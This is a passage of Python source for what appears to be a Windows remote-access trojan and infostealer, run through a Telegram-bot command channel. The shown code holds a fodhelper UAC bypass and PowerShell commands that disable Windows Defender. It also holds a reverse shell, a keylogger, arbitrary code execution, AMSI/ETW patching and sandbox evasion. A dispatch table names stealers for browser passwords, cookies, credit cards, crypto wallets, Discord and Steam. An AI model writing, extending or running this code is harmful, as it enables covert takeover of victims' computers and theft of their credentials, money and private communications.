    for hv,sub in KS:
        try:
            k=winreg.OpenKey(hv,sub);i=0
            while True:
                try:nm,d,_=winreg.EnumValue(k,i);res.append(f"[{sub}]\n  {nm}={str(d)[:200]}");i+=1
                except OSError:break
            winreg.CloseKey(k)
        except Exception:continue
    _stxt(res,"REGISTRY") if res else _st("REGISTRY","vide")

def _ins():
    res=[]
    for hv,sub in[(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
                  (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
                  (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall")]:
        try:
            k=winreg.OpenKey(hv,sub);i=0
            while True:
                try:
                    sn=winreg.EnumKey(k,i);sk=winreg.OpenKey(k,sn)
                    try:
                        nm,_=winreg.QueryValueEx(sk,"DisplayName")
                        try:v,_=winreg.QueryValueEx(sk,"DisplayVersion")
                        except:v="?"
                        res.append(f"{nm} v{v}")
                    except Exception:pass
                    winreg.CloseKey(sk);i+=1
                except OSError:break
            winreg.CloseKey(k)
        except Exception:continue
    _stxt(sorted(set(res)),"INSTALLED") if res else _st("INSTALLED","vide")

def _kl_pid(pid):
    try:subprocess.run(["taskkill","/PID",str(int(pid.strip())),"/F"],capture_output=True,timeout=5);_st("KILL",f"PID `{pid}` ok")
    except Exception as e:_st("KILL",f"`{e}`")

def _kl_name(nm):
    try:subprocess.run(["taskkill","/IM",nm.strip(),"/F"],capture_output=True,timeout=5);_st("KILLNAME",f"`{nm}` ok")
    except Exception as e:_st("KILLNAME",f"`{e}`")

def _mb(msg):
    threading.Thread(target=lambda:ctypes.windll.user32.MessageBoxW(0,msg,"System",0x10),daemon=True).start()
    _st("MSGBOX",f"affiché: `{msg}`")

def _wp(src):
    import tempfile
    if src.startswith("http"):
        try:
            r=_sess().get(src,timeout=30);tmp=Path(tempfile.mktemp(suffix=".jpg"));tmp.write_bytes(r.content);src=str(tmp)
        except Exception as e:_st("WP",f"err: `{e}`");return
    ctypes.windll.user32.SystemParametersInfoW(20,0,src,3);_st("WP","OK")

def _cd(p):
    try:os.chdir(p.strip());_st("CD",f"`{os.getcwd()}`")
    except Exception as e:_st("CD",f"`{e}`")

def _ls(p="."):
    try:
        L=[]
        for it in sorted(Path(p.strip()).iterdir()):
            try:
                s=it.stat()
                L.append(f"{'📁' if it.is_dir() else '📄'} {it.name:40} {s.st_size:>12} B  {datetime.fromtimestamp(s.st_mtime):%Y-%m-%d %H:%M}")
            except Exception:L.append(f"? {it.name}")
        _stxt(L,f"LS {p}") if L else _st("LS","vide")
    except Exception as e:_st("LS",f"`{e}`")

def _zp(path):
    import tempfile
    p=Path(path.strip())
    if not p.exists():_st("ZIP",f"introuvable: `{path}`");return
    zp=Path(tempfile.mktemp(suffix=".zip"))
    try:
        with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED,compresslevel=9) as z:
            if p.is_dir():
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try:z.write(fi,fi.relative_to(p.parent))
                        except Exception:pass
            else:z.write(p,p.name)
        _sfc(zp,cap=f"🗜 `{path}`")
    except Exception as e:_st("ZIP",f"`{e}`")
    finally:zp.unlink(missing_ok=True)

def _scrl(iv=30,ct=10):
    for i in range(ct):
        _ss()
        if i<ct-1:time.sleep(iv)
    _st("SCRLOOP",f"done {ct}")

def _dectok(raw):
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        if not key:continue
        try:
            pl=base64.b64decode(raw.split(":",1)[-1]+"==");r=_daes(pl,key)
            if r and len(r)>20:_st("DECRYPT",f"[{br}] `{r}`");return
        except Exception:continue
    _st("DECRYPT","échec")

def _uac_bypass():
    try:
        exe=sys.executable
        k=winreg.CreateKey(winreg.HKEY_CURRENT_USER,r"Software\Classes\ms-settings\shell\open\command")
        winreg.SetValueEx(k,"",0,winreg.REG_SZ,exe)
        winreg.SetValueEx(k,"DelegateExecute",0,winreg.REG_SZ,"")
        winreg.CloseKey(k)
        subprocess.Popen([r"C:\Windows\System32\fodhelper.exe"],
                         stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
        time.sleep(3)
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER,r"Software\Classes\ms-settings\shell\open\command")
        _st("UAC","✅ fodhelper bypass lancé")
    except Exception as e:_st("UAC",f"❌ `{e}`")

def _disable_av():
    cmds=[
        'Set-MpPreference -DisableRealtimeMonitoring $true',
        'Set-MpPreference -DisableIOAVProtection $true',
        'Set-MpPreference -DisableBehaviorMonitoring $true',
        'Set-MpPreference -DisableBlockAtFirstSeen $true',
        'Add-MpPreference -ExclusionPath "C:\\"',
        f'Add-MpPreference -ExclusionProcess "{sys.executable}"',
    ]
    for c in cmds:
        try:subprocess.run(["powershell","-NoProfile","-NonInteractive","-Command",c],capture_output=True,timeout=10)
        except Exception:pass
    _st("AV","✅ Defender suppression envoyée")

def _rshell(ip,port):
    def _run():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.connect((ip,int(port)));s.settimeout(60)
            while True:
                try:
                    cmd=s.recv(4096).decode("utf-8",errors="replace").strip()
                    if not cmd:continue
                    if cmd.lower() in("exit","quit"):break
                    try:
                        r=subprocess.run(cmd,shell=True,capture_output=True,timeout=30,
                                         text=True,encoding="utf-8",errors="replace")
                        out=(r.stdout+r.stderr) or f"[exit {r.returncode}]"
                    except Exception as e:out=f"[err: {e}]"
                    s.sendall((out+"\n>>> ").encode("utf-8",errors="replace"))
                except socket.timeout:s.sendall(b"[timeout]\n>>> ")
                except Exception:break
            s.close()
        except Exception:pass
    threading.Thread(target=_run,daemon=True).start()
    _st("RSHELL",f"✅ connexion → `{ip}:{port}`")

# ── KEYLOGGER ─────────────────────────────────────────────────────────────────
_KLB=[];_KLA=False;_KLT=None;_KLL=threading.Lock();_KLN=500;_KLS=60;_KLW=""

def _kstart():
    global _KLA,_KLT,_KLB
    if _KLA:_st("KL","déjà actif");return
    kb=_im("keyboard");_KLA=True;_KLB=[]
    def _ok(ev):
        global _KLW
        if not _KLA:return
        with _KLL:
            try:
                hwnd=ctypes.windll.user32.GetForegroundWindow()
                buf=ctypes.create_unicode_buffer(256)
                ctypes.windll.user32.GetWindowTextW(hwnd,buf,256)
                nw=buf.value
                if nw and nw!=_KLW:_KLB.append(f"\n[{nw}]\n");_KLW=nw
            except Exception:pass
            _KLB.append(ev.name)
            if len(_KLB)>=_KLN:_kflush()
    kb.on_press(_ok)
    def _af():
        while _KLA:
            time.sleep(_KLS)
            with _KLL:
                if _KLB:_kflush()
    _KLT=threading.Thread(target=_af,daemon=True);_KLT.start();_st("KL","✅")

def _kflush():
    global _KLB
    if not _KLB:return
    tx=" ".join(_KLB)
    out=Path(os.getenv("TEMP",""))/f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(tx,encoding="utf-8");_sf(out,cap="⌨️ keylog");out.unlink(missing_ok=True);_KLB=[]

def _kdump():
    global _KLA;_KLA=False
    try:_im("keyboard").unhook_all()
    except Exception:pass
    with _KLL:
        if not _KLB:_st("KL","vide");return
        _kflush()

def _ep(code):
    import io,contextlib
    b=io.StringIO()
    try:
        with contextlib.redirect_stdout(b),contextlib.redirect_stderr(b):exec(code,{"__builtins__":__builtins__})
    except Exception as e:b.write(f"\nException: {e}")
    _st("PY",f"```\n{b.getvalue()[:3800]}\n```")

# ── C2 LOOP ───────────────────────────────────────────────────────────────────
_LU=0;_PI=2;_MB_INT=60

_DSP={
    "/info":_si,"/steal_all":None,"/browsers":_sbr,"/cookies":_sck,"/cc":_scc,
    "/autofill":_saf,"/history":_shi,"/discord":_sdc,"/wallets":_swl,"/extensions":_sex,
    "/steam":_sst,"/telegram":_stg,"/wifi":_swifi,"/files":_sfi,"/clipboard":_scb,
    "/screen":_ss,"/webcam":_swc,"/keystart":_kstart,"/keydump":_kdump,"/persist":_per,
    "/firefox":_sfx,"/passwords":_pw_cm,"/processes":_ps,"/netstat":_ns,
    "/registry":_reg_dump,"/installed":_ins,"/uac":_uac_bypass,"/disableav":_disable_av,
    "/cleanup":_cleanup,"/selfdelete":_self_delete,
    "/amsi":_amsi_patch,"/etw":_etw_patch,"/unhook":_unhook_ntdll,
}

def _all():
    _si()
    tasks=[_sbr,_sck,_scc,_saf,_shi,_sdc,_swl,_sex,_sst,_stg,_swifi,_sfi,_scb,_ss,_sfx,_pw_cm,_ps,_ns,_reg_dump,_ins]
    with ThreadPoolExecutor(max_workers=12) as ex:
        fts={ex.submit(fn):fn.__name__ for fn in tasks}
        for ft in as_completed(fts,timeout=240):
            try:ft.result()
            except Exception as e:_st("ERR",f"`{fts[ft]}`: `{e}`")

_DSP["/steal_all"]=_all

def _handle(tx,fc):
    if str(fc)!=_cid():return
    tx=tx.strip()
    if tx in _DSP:threading.Thread(target=_DSP[tx],daemon=True).start();return
    if tx.startswith("/sh "):threading.Thread(target=lambda:_sh(tx[4:]),daemon=True).start()
    elif tx.startswith("/py "):threading.Thread(target=lambda:_ep(tx[4:]),daemon=True).start()
    elif tx.startswith("/dl "):threading.Thread(target=lambda:_dl(tx[4:]),daemon=True).start()
    elif tx.startswith("/ul "):
        p=tx[4:].split(" ",1)
        if len(p)==2:threading.Thread(target=lambda:_ul(p[0],p[1]),daemon=True).start()
        else:_st("UL","Usage: `/ul <url> <dest>`")
    elif tx.startswith("/kill "):threading.Thread(target=lambda:_kl_pid(tx[6:]),daemon=True).start()
    elif tx.startswith("/killname "):threading.Thread(target=lambda:_kl_name(tx[10:]),daemon=True).start()
    elif tx.startswith("/msgbox "):_mb(tx[8:])
    elif tx.startswith("/wallpaper "):threading.Thread(target=lambda:_wp(tx[11:]),daemon=True).start()
    elif tx.startswith("/cd "):_cd(tx[4:])
    elif tx.startswith("/ls"):_ls(tx[3:].strip() or".")
    elif tx.startswith("/zip "):threading.Thread(target=lambda:_zp(tx[5:]),daemon=True).start()
    elif tx.startswith("/mic"):
        p=tx.split();threading.Thread(target=lambda:_mic(int(p[1]) if len(p)>1 and p[1].isdigit() else 10),daemon=True).start()
    elif tx.startswith("/scrloop"):
        p=tx.split()
        threading.Thread(target=lambda:_scrl(int(p[1]) if len(p)>1 and p[1].isdigit() else 30,
                                              int(p[2]) if len(p)>2 and p[2].isdigit() else 10),daemon=True).start()
    elif tx.startswith("/decrypt "):_dectok(tx[9:].strip())
    elif tx.startswith("/rshell "):
        p=tx[8:].split(" ",1)
        if len(p)==2:threading.Thread(target=lambda:_rshell(p[0],p[1]),daemon=True).start()
        else:_st("RSHELL","Usage: `/rshell <ip> <port>`")
    elif tx=="/help":
        cmds=sorted(list(_DSP.keys())+["/sh","/py","/dl","/ul","/kill","/killname",
            "/msgbox","/wallpaper","/cd","/ls","/zip","/mic","/scrloop","/decrypt","/rshell"])
        _st("HELP"," ".join(cmds))

def _gupd():
    global _LU
    try:
        r=_sess().get(f"{_burl()}/getUpdates",params={"offset":_LU+1,"timeout":30,"limit":10},timeout=35)
        if not r.ok:return[]
        d=r.json()
        if not d.get("ok"):return[]
        u=d["result"]
        if u:_LU=u[-1]["update_id"]
        return u
    except Exception:return[]

def _c2():
    for a in range(10):
        if _vt():break
        time.sleep(5+a*2)
    else:return
    _st("ONLINE",f"🟢 *v17-obf*\nHost:`{socket.gethostname()}`\nUser:`{os.getenv('USERNAME')}`\nPID:`{os.getpid()}`")
    bk=_PI
    while True:
        try:
            u=_gupd();bk=_PI
            for upd in u:
                msg=upd.get("message") or upd.get("edited_message")
                if not msg:continue
                tx=msg.get("text","");ci=msg.get("chat",{}).get("id")
                if tx and ci:threading.Thread(target=_handle,args=(tx,ci),daemon=True).start()
        except Exception:bk=min(bk*2,_MB_INT)
        time.sleep(bk+random.uniform(0,1))

# ── ENTRY ─────────────────────────────────────────────────────────────────────
def run():
    # evasion avant tout
    _unhook_ntdll()
    _amsi_patch()
    _etw_patch()
    if not getattr(sys,"frozen",False):_ideps()
    if _sandbox():return
    _jit(3,2)
    threading.Thread(target=_all,daemon=True).start()
    threading.Thread(target=_c2,daemon=False).start()

if __name__=="__main__":
    run()